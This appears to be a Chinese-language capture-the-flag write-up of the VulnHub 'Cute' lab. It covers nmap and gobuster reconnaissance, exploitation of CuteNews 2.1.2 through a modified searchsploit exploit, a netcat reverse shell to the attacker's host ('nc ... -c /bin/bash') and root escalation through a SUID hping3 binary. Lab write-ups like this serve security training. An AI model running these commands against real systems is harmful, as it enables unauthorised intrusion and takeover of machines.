---
date: 2023-07-26T11:57:37+08:00
title : 'VulnHub-Cute'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.93 scan initiated Wed Jul 26 00:22:42 2023 as: nmap -sT -sC -sV -O -A -p22,80,88,110,995 -o nmap_details.txt 192.168.56.106
Nmap scan report for 192.168.56.106
Host is up (0.0011s latency).

PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 04d06ec4ba4a315a6fb3eeb81bed5ab7 (RSA)
|   256 24b3df010bcac2ab2ee949b058086afa (ECDSA)
|_  256 6ac4356a7a1e7e51855b815c7c744984 (ED25519)
80/tcp  open  http     Apache httpd 2.4.38 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.38 (Debian)
88/tcp  open  http     nginx 1.14.2
|_http-title: 404 Not Found
|_http-server-header: nginx/1.14.2
110/tcp open  pop3     Courier pop3d
|_pop3-capabilities: TOP USER IMPLEMENTATION(Courier Mail Server) UTF8(USER) PIPELINING LOGIN-DELAY(10) UIDL STLS
| ssl-cert: Subject: commonName=localhost/organizationName=Courier Mail Server/stateOrProvinceName=NY/countryName=US
| Subject Alternative Name: email:postmaster@example.com
| Not valid before: 2020-09-17T16:28:06
|_Not valid after:  2021-09-17T16:28:06
995/tcp open  ssl/pop3 Courier pop3d
|_pop3-capabilities: TOP USER IMPLEMENTATION(Courier Mail Server) UTF8(USER) LOGIN-DELAY(10) UIDL PIPELINING
| ssl-cert: Subject: commonName=localhost/organizationName=Courier Mail Server/stateOrProvinceName=NY/countryName=US
| Subject Alternative Name: email:postmaster@example.com
| Not valid before: 2020-09-17T16:28:06
|_Not valid after:  2021-09-17T16:28:06
|_ssl-date: TLS randomness does not represent time
MAC Address: 08:00:27:FE:44:B2 (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.6
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

#gobuster dir -u http://192.168.56.106 -w /usr/share/wordlists/dirb/big.txt -x html,txt,php
/.htaccess            (Status: 403) [Size: 279]
/.htaccess.html       (Status: 403) [Size: 279]
/.htaccess.php        (Status: 403) [Size: 279]
/.htaccess.txt        (Status: 403) [Size: 279]
/.htpasswd.txt        (Status: 403) [Size: 279]
/.htpasswd.html       (Status: 403) [Size: 279]
/.htpasswd            (Status: 403) [Size: 279]
/.htpasswd.php        (Status: 403) [Size: 279]
/LICENSE.txt          (Status: 200) [Size: 3119]
/captcha.php          (Status: 200) [Size: 93]
/core                 (Status: 301) [Size: 315] [--> http://192.168.56.106/core/]
/docs                 (Status: 301) [Size: 315] [--> http://192.168.56.106/docs/]
/example.php          (Status: 200) [Size: 9522]
/favicon.ico          (Status: 200) [Size: 1150]
/index.html           (Status: 200) [Size: 10701]
/index.php            (Status: 200) [Size: 6175]
/libs                 (Status: 301) [Size: 315] [--> http://192.168.56.106/libs/]
/manual               (Status: 301) [Size: 317] [--> http://192.168.56.106/manual/]
/popup.php            (Status: 200) [Size: 28]
/print.php            (Status: 200) [Size: 28]
/rss.php              (Status: 200) [Size: 105]
/search.php           (Status: 200) [Size: 5182]
/server-status        (Status: 403) [Size: 279]
/skins                (Status: 301) [Size: 316] [--> http://192.168.56.106/skins/]
/snippet.php          (Status: 200) [Size: 0]
/uploads              (Status: 301) [Size: 318] [--> http://192.168.56.106/uploads/]
Progress: 81746 / 81880 (99.84%)
```

打开index.php发现是登录页面，并在底部发现服务器架设了CuteNews 2.1.2

```text
#searchsploit CuteNews 2.1.2
-------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                              |  Path
-------------------------------------------------------------------------------------------- ---------------------------------
CuteNews 2.1.2 - 'avatar' Remote Code Execution (Metasploit)                                | php/remote/46698.rb
CuteNews 2.1.2 - Arbitrary File Deletion                                                    | php/webapps/48447.txt
CuteNews 2.1.2 - Authenticated Arbitrary File Upload                                        | php/webapps/48458.txt
CuteNews 2.1.2 - Remote Code Execution                                                      | php/webapps/48800.py
-------------------------------------------------------------------------------------------- ---------------------------------

#searchsploit CuteNews -m 48800.py
```

镜像到工作文件夹

```text
执行后发现报错，检查源码发现其中的路径有错误，源代码中是<HOST>/CuteNew/index.php
但实际上是<HOST>/index.php
```

修改源代码后再次执行成功获得shell

```text
command>
```

使用nc将shell再次反推回来方便操作

```text
command> nc 192.168.56.102 -c /bin/bash
www-data@cute:/var/www/html/uploads$ find / -perm -u=s -type f 2>/dev/null
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/su
/usr/bin/pkexec
/usr/bin/sudo
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/mount
/usr/sbin/hping3
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
```

发现可以利用hping3的SUID提权

运行/usr/sbin/hping3

```text
hping>/bin/sh -p
# id
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)
```

成功提权

```text
# cat root.txt
0b18032c2d06d9e738ede9bc24795ff2
```
